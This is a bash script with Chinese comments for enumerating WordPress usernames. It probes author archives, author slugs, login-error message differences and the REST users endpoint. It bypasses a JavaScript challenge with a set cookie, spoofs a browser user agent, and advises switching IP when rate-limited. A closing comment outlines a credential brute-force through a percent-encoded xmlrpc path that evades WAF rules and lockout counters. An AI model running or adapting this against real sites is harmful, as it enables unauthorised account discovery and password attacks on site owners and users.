#!/usr/bin/env bash
# WordPress 双路用户名枚举：作者归档（/?author=<n> 与 /author/<slug>/）+ /wp-login.php 失败文案差分
# 用法: ./wp_enum.sh https://blog.example.com 1 10
# 判据:
#   author 页  : HTTP 200/500 且 <title> 含 ", Author at "   -> 取到账号（title 前缀即 nicename/显示名）
#                HTTP 404 / "rest_forbidden" / 空             -> 无此 ID（阴性对照，必须有一条落在 404）
#                HTTP 301                                     -> 该 ID 改 slug，跟 Location
#   author slug: /author/<slug>/ 回 200 且 title 同型          -> 该 slug 是有效用户（不依赖 ID 递增）
#   wp-login   : "is not registered on this site"            -> 账号不存在
#                "The password you entered for the username" -> 账号存在（口令错）
#                "too many|locked|retry later"               -> 已限速，降频或换 IP

set -u
HOST="${1:?usage: $0 https://host start end}"
START="${2:-1}"
END="${3:-10}"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
# 前置 JS 挑战（LiteSpeed/hc 系列）只需手动置位，不必跑 JS
COOKIE="hc_js_gate=1"

echo "== stage 1: /?author=<n> =="
FOUND=""
for i in $(seq "$START" "$END"); do
  body=$(mktemp)
  code=$(curl -sS -m 15 -o "$body" -w '%{http_code}' \
         -H "Cookie: $COOKIE" -A "$UA" "$HOST/?author=$i" 2>/dev/null)
  title=$(grep -oE '<title>[^<]*</title>' "$body" | head -1)
  if echo "$title" | grep -q ', Author at '; then
    user=$(echo "$title" | sed -E 's/.*<title>([^,]*), Author at .*/\1/')
    echo "[+] id=$i HTTP=$code user=$user"
    FOUND="$FOUND $user"
    # 顺带抓页面自曝的 slug 链接，供 stage 2 使用
    grep -oE 'href="[^"]*/author/[^"/]+' "$body" | sed -E 's|.*/author/||' | sort -u | sed 's/^/    slug: /'
  else
    echo "[-] id=$i HTTP=$code $title"
  fi
  rm -f "$body"
done

echo
echo "== stage 2: /author/<slug>/ 直路（主题禁 ?author= 时的备用面）=="
for s in $(echo "$FOUND" | tr ' ' '\n' | sed '/^$/d'); do
  body=$(mktemp)
  code=$(curl -sS -m 15 -o "$body" -w '%{http_code}' \
         -H "Cookie: $COOKIE" -A "$UA" "$HOST/author/$s/" 2>/dev/null)
  title=$(grep -oE '<title>[^<]*</title>' "$body" | head -1)
  echo "[?] slug=$s HTTP=$code $title"
  rm -f "$body"
done

echo
echo "== stage 3: /wp-login.php 交叉确认 =="
# 先取 wordpress_test_cookie
curl -sS -m 15 -o /dev/null -c /tmp/wpcj.txt -H "Cookie: $COOKIE" -A "$UA" "$HOST/wp-login.php"
for u in $FOUND nosuchuser_probe_$$; do
  resp=$(curl -sS -m 15 -b /tmp/wpcj.txt \
        -H "Cookie: $COOKIE; wordpress_test_cookie=WP%20Cookie%20check" -A "$UA" \
        --data-urlencode "log=$u" --data-urlencode "pwd=WrongPass!$$" \
        -d 'wp-submit=Log+In&testcookie=1' "$HOST/wp-login.php")
  if echo "$resp" | grep -q "is not registered on this site"; then
    echo "[x] $u -> NOT REGISTERED"
  elif echo "$resp" | grep -q "The password you entered for the username"; then
    echo "[+] $u -> EXISTS (wrong password)"
  elif echo "$resp" | grep -qiE 'too many|locked|retry later'; then
    echo "[!] $u -> RATE LIMITED / LOCKED（换 IP 或降低频率）"
  else
    echo "[?] $u -> 文案不匹配，人工看回包"
  fi
  sleep 1
done

echo
echo "== stage 4: 阴性对照（REST 是否已封；封了也不影响上面两路）=="
for p in "/wp-json/wp/v2/users" "/?rest_route=/wp/v2/users"; do
  printf '%s -> ' "$p"
  curl -sS -m 15 -o /tmp/r.json -w '%{http_code}\n' -H "Cookie: $COOKIE" -A "$UA" "$HOST$p"
  head -c 160 /tmp/r.json; echo
done

# ---------------------------------------------------------------
# 拿到用户名清单后的下一步（见 kb code=wordpress-xmlrpc-percent-encoding-waf-bypass-unlimited-crede）
#   POST /xmlrpc%2ephp （curl --path-as-is，绕过按路径字面匹配的 WAF 403）
#   system.multicall 单请求打包 30 组 <username,password>
#   判据：响应含 <name>blogName</name> = 命中；faultCode 403 "Incorrect username or password." = 该组失败
#   该通道在很多站点不共享 wp-login 的失败计数与限速，是等价的在线口令校验面。
# ---------------------------------------------------------------